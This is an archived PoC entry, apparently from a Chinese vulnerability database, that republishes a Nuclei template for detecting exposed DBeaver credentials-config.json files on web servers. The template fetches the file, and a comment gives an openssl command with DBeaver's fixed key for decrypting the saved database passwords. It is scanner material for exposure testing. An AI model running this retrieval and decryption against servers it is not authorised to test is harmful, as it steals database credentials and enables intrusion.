---
title: 'dbeaver-credentials: DBeaver - Credentials Discovery'
cve: ''
severity: 中危
type: ''
vendor: ''
product: DBeaver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/dbeaver-credentials.yaml
biupoc_url: https://poc.biu.life/ti/tx-XUA1yZWzTuWd39GiWP0v8ZtlppC7_6cXTjD6fVht5Ec5pXi3oZlcW5m5JbbDZ7Fy4_xsSIwJdqPPx8tnS
references:
- https://stackoverflow.com/questions/39928401/recover-db-password-stored-in-my-dbeaver-connection
- https://gist.github.com/johnidm/87379025c891878022706a6f2afc0ef7
- https://dbeaver.com/docs/cloudbeaver/User-credentials-storage/
- https://keydecryptor.com/blog/recover-dbeaver-password
- https://simonsc.medium.com/how-to-extract-saved-passwords-from-dbeaver-1cbc8aea6f5d
- https://bugdays.com/dbeaver-password-decrypter/
- https://tatsh.github.io/dbeaver-creds/
- https://github.com/Tatsh/dbeaver-creds
- https://dbeaver.com/docs/dbeaver/Admin-Manage-Connections/
- https://keydecryptor.com/decryption-tools/dbeaver
---

# dbeaver-credentials: DBeaver - Credentials Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tx-XUA1yZWzTuWd39GiWP0v8ZtlppC7_6cXTjD6fVht5Ec5pXi3oZlcW5m5JbbDZ7Fy4_xsSIwJdqPPx8tnS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：DBeaver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DBeaver credentials were discovered.

## PoC

```yaml
id: dbeaver-credentials

info:
  name: DBeaver - Credentials Discovery
  author: geeknik,j4vaovo
  severity: medium
  description: DBeaver credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: exposure,dbeaver,vuln
variables:
  str: "{{rand_base(6)}}"

http:
  - raw:
      - |
        GET /{{str}}.json HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /.dbeaver/credentials-config.json HTTP/1.1
        Host: {{Hostname}}

    # To decode the credentials file, use following command:
    # openssl aes-128-cbc -d -K "babb4a9f774ab853c96c2d653dfe544a" -iv 00000000000000000000000000000000 -in credentials-config.json | dd bs=1 skip=16 2>/dev/null
    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_2 == 200"
          - "len(body_2) > 2"
          - "contains(header_2, 'application/octet-stream')"
          - "len(body_1) != len(body_2)"
          - "!contains(tolower(body_2), '<html')"
          - "!contains(tolower(body_2), '<body')"
          - "!contains(tolower(body_2), '<iframe')"
        condition: and
# digest: 4b0a00483046022100dfea2049f867d974fa8da3533ceb8ba345a1b01eca415893c9e99acd6a24271c02210081b013f04affa88685688a61b67df122453fd1b1079047373eb84161cf3ef655:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dbeaver-credentials-dbeaver-credentials-discovery.yaml`](../../pocs/2025/2025_dbeaver-credentials-dbeaver-credentials-discovery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/dbeaver-credentials.yaml
- https://stackoverflow.com/questions/39928401/recover-db-password-stored-in-my-dbeaver-connection
- https://gist.github.com/johnidm/87379025c891878022706a6f2afc0ef7
- https://dbeaver.com/docs/cloudbeaver/User-credentials-storage/
- https://keydecryptor.com/blog/recover-dbeaver-password
- https://simonsc.medium.com/how-to-extract-saved-passwords-from-dbeaver-1cbc8aea6f5d
- https://bugdays.com/dbeaver-password-decrypter/
- https://tatsh.github.io/dbeaver-creds/
- https://github.com/Tatsh/dbeaver-creds
- https://dbeaver.com/docs/dbeaver/Admin-Manage-Connections/
- https://keydecryptor.com/decryption-tools/dbeaver
